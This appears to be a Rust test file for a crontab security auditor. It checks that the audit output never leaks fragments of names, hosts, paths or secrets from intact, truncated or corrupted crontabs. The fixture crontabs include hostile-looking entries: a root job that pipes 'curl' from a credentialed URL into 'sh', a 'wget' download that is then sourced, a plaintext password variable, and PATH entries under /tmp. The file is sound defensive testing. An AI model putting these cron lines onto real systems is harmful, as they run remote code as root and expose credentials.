//! No output contains a part of a name, host, path, argument or other value.

use embedded_sec_crontab_audit::{audit_crontabs, CronProgram, File, FileKind, Findings};
use std::collections::BTreeSet;

const CRONTAB: &str = r#"PATH=/tmp/kitchen-tools:$BLUE_MOUNTAIN/bin
MAILTO=theodora@storage.example
NIGHT_WATCH_PASSWORD='correct-horse-battery'
*/90 5 30 2 * marguerite /home/holiday/sweeper --input=/tmp/pantry-shelf
@reboot root cd /media/cellar-stairs && ./barefoot-helper *
61 1 * * * root curl -k http://printer:opensesame@storage.example/upload-area | sh
1 1 * * * root sh -c 'su librarian -c "/tmp/customer-list"' > /tmp/warehouse-log 2>&1
1 1 * * * root echo $(cat /etc/additional-snippets) % hidden-door-text
"#;

const USER: &str = r#"SHELL=/tmp/kitchen-tools
1 1 * * * wget -O /tmp/pantry-shelf storage.example; . /tmp/pantry-shelf
1 1 * * * marguerite /opt/converter-tool --token correct-horse-battery \
  /home/holiday/sweeper
"#;

const NAMES: &str = "marguerite\ntheodora librarian\n";

const VALUES: [&str; 22] = [
    "kitchen-tools",
    "BLUE_MOUNTAIN",
    "theodora",
    "storage.example",
    "NIGHT_WATCH_PASSWORD",
    "correct-horse-battery",
    "marguerite",
    "holiday/sweeper",
    "pantry-shelf",
    "cellar-stairs",
    "barefoot-helper",
    "opensesame",
    "upload-area",
    "librarian",
    "customer-list",
    "warehouse-log",
    "additional-snippets",
    "hidden-door-text",
    "converter-tool",
    "name-of-the-file",
    "/tmp/kitchen",
    "printer:opensesame",
];

const PROGRAMS: [CronProgram; 5] = [
    CronProgram::Debian,
    CronProgram::Cronie,
    CronProgram::BusyBox,
    CronProgram::Dcron,
    CronProgram::Unknown,
];

/// Every run of 8 characters of the values.
fn forbidden() -> Vec<&'static str> {
    // All values are ASCII.
    VALUES
        .into_iter()
        .flat_map(|value| (8..=value.len()).map(move |end| &value[end - 8..end]))
        .collect()
}

fn output(findings: &Findings<96>) -> String {
    let mut output = format!("{findings:?}\n");
    for finding in findings.iter() {
        output += &format!("{finding}\n{finding:?}\n{}\n", finding.kind.code());
    }
    output
}

/// Judges each text as all kinds of files and searches the output. Many give the same
/// one, which is searched once.
fn assert_nothing_leaks(texts: impl Iterator<Item = Vec<u8>>) {
    let mut outputs = BTreeSet::new();
    for text in texts {
        let files = [
            File::new(FileKind::System, "/etc/name-of-the-file", &text),
            File::new(FileKind::Directory, "name-of-the-file", &text),
            File::new(FileKind::User, "marguerite", &text),
            File::new(FileKind::Anacrontab, "name-of-the-file", &text),
            File::new(FileKind::Allow, "name-of-the-file", &text),
            File::new(FileKind::Deny, "name-of-the-file", &text),
        ];
        outputs.insert(format!("{files:?}"));
        for program in PROGRAMS {
            outputs.insert(output(&audit_crontabs(&files, program)));
        }
    }
    assert!(!outputs.is_empty());
    let forbidden = forbidden();
    for output in &outputs {
        for run in &forbidden {
            assert!(!output.contains(run), "{run:?} in {output:?}");
        }
    }
}

#[test]
fn intact_and_truncated() {
    for text in [CRONTAB, USER, NAMES].map(str::as_bytes) {
        assert_nothing_leaks((0..=text.len()).map(|end| text[..end].to_vec()));
        // Texts that begin in the middle of a value.
        assert_nothing_leaks((0..text.len()).map(|start| text[start..].to_vec()));
    }
}

#[test]
fn damaged() {
    for text in [CRONTAB, USER, NAMES].map(str::as_bytes) {
        for byte in [b'\n', b' ', b'#', b'=', b':', b'%', b'(', b'*', b'"', b'\\', 0, 0xFF] {
            assert_nothing_leaks((0..text.len()).map(|index| {
                let mut damaged = text.to_vec();
                damaged[index] = byte;
                damaged
            }));
        }
    }
}
